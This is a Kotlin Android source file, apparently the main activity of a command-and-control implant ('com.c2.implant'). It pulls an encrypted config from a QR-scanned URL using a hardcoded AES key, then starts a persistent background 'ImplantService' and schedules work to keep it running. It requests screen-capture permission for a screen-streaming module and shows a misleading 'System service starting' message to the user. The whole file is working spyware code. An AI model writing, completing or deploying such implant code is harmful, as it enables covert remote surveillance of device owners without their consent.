package com.c2.implant

import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.util.Base64
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import com.c2.implant.core.ConfigStore
import com.c2.implant.core.ImplantConfig
import com.c2.implant.persist.WorkScheduler
import com.journeyapps.barcodescanner.ScanContract
import com.journeyapps.barcodescanner.ScanOptions
import kotlinx.coroutines.*
import kotlinx.serialization.json.*
import java.net.HttpURLConnection
import java.net.URL
import javax.crypto.Cipher
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec

object BootstrapKey {
      private const val SECRET_B64 = "ipH6J9v/WkKuYoprR+CmWIqY16SY8suUBth1ufcdH2c="
    fun derive(): ByteArray =
        try { Base64.decode(SECRET_B64, Base64.NO_WRAP) }
        catch (_: Exception) { ByteArray(32) }
}

class MainActivity : AppCompatActivity() {
    private val scanLauncher =
        registerForActivityResult(ScanContract()) { result ->
            val url = result.contents
            if (url.isNullOrBlank()) {
                Toast.makeText(this, "Cancelled", Toast.LENGTH_SHORT).show()
                finish()
                return@registerForActivityResult
            }
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val cfg = fetchAndDecrypt(url)
                    withContext(Dispatchers.Main) {
                        if (cfg == null) {
                            Toast.makeText(this@MainActivity,
                                "Provisioning failed",
                                Toast.LENGTH_LONG).show()
                            finish()
                        } else {
                            ConfigStore.save(this@MainActivity, cfg)
                            startImplant()
                        }
                    }
                } catch (t: Throwable) {
                    withContext(Dispatchers.Main) {
                        Toast.makeText(this@MainActivity,
                            "Provisioning error: ${t.message}",
                            Toast.LENGTH_LONG).show()
                        finish()
                    }
                }
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        startActivity(Intent(this, PermissionActivity::class.java))
        if (!ConfigStore.exists(this)) {
            val opts = ScanOptions()
                .setDesiredBarcodeFormats(ScanOptions.QR_CODE)
                .setPrompt("Scan provisioning code")
                .setBeepEnabled(false)
            scanLauncher.launch(opts)
        } else {
            startImplant()
        }
    }

    private fun fetchAndDecrypt(provisionUrl: String): ImplantConfig? {
        val conn = (URL(provisionUrl).openConnection() as HttpURLConnection)
            .apply {
                requestMethod = "GET"
                connectTimeout = 15000
                readTimeout = 15000
                setRequestProperty("User-Agent", "Mozilla/5.0")
            }
        if (conn.responseCode != 200) {
            android.util.Log.w("provision", "HTTP ${conn.responseCode}")
            return null
        }
        val body = conn.inputStream.bufferedReader().readText()
        conn.disconnect()

        val json = Json { ignoreUnknownKeys = true }
        val obj = json.parseToJsonElement(body).jsonObject
        val blobB64 = obj["blob"]!!.jsonPrimitive.content
        val nonceB64 = obj["nonce"]!!.jsonPrimitive.content

        val key = BootstrapKey.derive()
        val nonce = Base64.decode(nonceB64, Base64.NO_WRAP)
        val ct = Base64.decode(blobB64, Base64.NO_WRAP)

        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"),
            GCMParameterSpec(128, nonce))
        cipher.updateAAD("c2-provision-v1".toByteArray())
        val plaintext = cipher.doFinal(ct).decodeToString()

        return json.decodeFromString(ImplantConfig.serializer(), plaintext)
    }

    private fun requestScreenCaptureOnce() {
        val mpm = getSystemService(MEDIA_PROJECTION_SERVICE)
            as android.media.projection.MediaProjectionManager
        startActivityForResult(mpm.createScreenCaptureIntent(), 9001)
    }

    override fun onActivityResult(
        requestCode: Int, resultCode: Int, data: android.content.Intent?
    ) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 9001 && resultCode == RESULT_OK && data != null) {
            com.c2.implant.modules.ScreenStreamModule
                .setProjectionFromResult(this, resultCode, data)
        }
    }

    private fun startImplant() {
        WorkScheduler.schedule(this)
        val i = Intent(this, ImplantService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(i)
        } else {
            startService(i)
        }
        Toast.makeText(this, "System service starting",
            Toast.LENGTH_SHORT).show()
        finish()
    }
}
